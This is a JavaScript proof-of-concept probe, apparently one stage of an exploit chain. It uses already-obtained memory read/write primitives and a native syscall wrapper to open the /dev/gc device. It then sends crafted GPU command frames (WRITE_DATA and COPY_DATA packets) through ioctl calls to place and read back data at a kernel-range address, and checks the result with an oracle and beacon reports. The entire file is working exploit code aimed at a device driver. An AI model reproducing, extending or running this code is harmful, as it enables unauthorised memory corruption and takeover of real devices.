// probe484 — placement-only: six corrected WRITE_DATA frames place the IB at
// 0xf800145000, then COPY_DATA reads its first dword (expect 0xc0044000).
// R0 open | R1..R6 writes | R7 copytc | R8 RD | R9 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const IB = [0xc0044000, 0x00100002, IB_LO, IB_HI, 0x0100226e, 0x00000000];
let P = 0, F = 0, C = 0, ro = 0, fd = -1, val = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 10;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 6) { const i = R - 1; writeframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), CL('x' + i), ER]; }
  if (R === 7) { copytc(IB_LO, IB_HI); return [FR('c'), CL('xc'), ER]; }
  if (R === 8) return [RD('r'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P484O', `fd=${fd}`); return false; }
  if (R === 8) { val = oracle(); beacon('P484A', `d0=0x${val.toString(16)}`); return false; }
  if (R === 9) { beacon('P484', `d0=0x${val.toString(16)}|ok=${val === 0xc0044000 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
